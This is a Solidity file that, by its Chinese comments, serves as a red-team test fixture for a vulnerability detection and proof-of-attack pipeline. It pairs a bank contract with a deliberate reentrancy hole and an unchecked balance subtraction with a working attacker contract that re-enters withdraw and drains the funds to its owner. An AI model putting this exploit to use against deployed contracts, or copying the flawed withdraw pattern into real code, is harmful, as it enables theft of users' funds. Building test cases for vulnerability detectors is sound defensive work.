// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/**
 * 红蓝对抗测试 - 标准重入漏洞合约
 * 用于验证完整的检测 -> 分析 -> PoA 生成 -> 验证流程
 */
contract VulnerableBank {
    mapping(address => uint256) public balances;
    
    event Deposit(address indexed user, uint256 amount);
    event Withdraw(address indexed user, uint256 amount);
    
    // 存款
    function deposit() public payable {
        require(msg.value > 0, "Must deposit something");
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }
    
    // 提款 - 存在重入漏洞！
    // 漏洞点：先转账，后更新余额
    function withdraw(uint256 amount) public {
        require(balances[msg.sender] >= amount, "Insufficient balance");
        
        // 🚨 漏洞：在更新状态前进行外部调用
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");
        
        // 状态更新在外部调用之后（使用 unchecked 允许下溢以演示漏洞）
        unchecked {
            balances[msg.sender] -= amount;
        }
        emit Withdraw(msg.sender, amount);
    }
    
    // 查询余额
    function getBalance(address user) public view returns (uint256) {
        return balances[user];
    }
    
    // 合约余额
    function contractBalance() public view returns (uint256) {
        return address(this).balance;
    }
}

/**
 * 攻击合约 - 用于验证漏洞
 */
contract ReentrancyAttacker {
    VulnerableBank public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks = 5; // Limit reentrancy depth
    
    constructor(address _target) {
        target = VulnerableBank(_target);
    }
    
    // 开始攻击
    function attack() public payable {
        require(msg.value > 0, "Need funds to attack");
        attackAmount = msg.value;
        attackCount = 0;
        
        // 存款
        target.deposit{value: msg.value}();
        
        // 触发重入
        target.withdraw(msg.value);
    }
    
    // 接收函数 - 重入点
    receive() external payable {
        attackCount++;
        
        if (attackCount <= maxAttacks && address(target).balance >= attackAmount) {
            // 重入攻击
            target.withdraw(attackAmount);
        }
    }
    
    // 提取利润
    function withdraw() public {
        (bool success, ) = payable(msg.sender).call{value: address(this).balance}("");
        require(success, "Withdraw failed");
    }
}
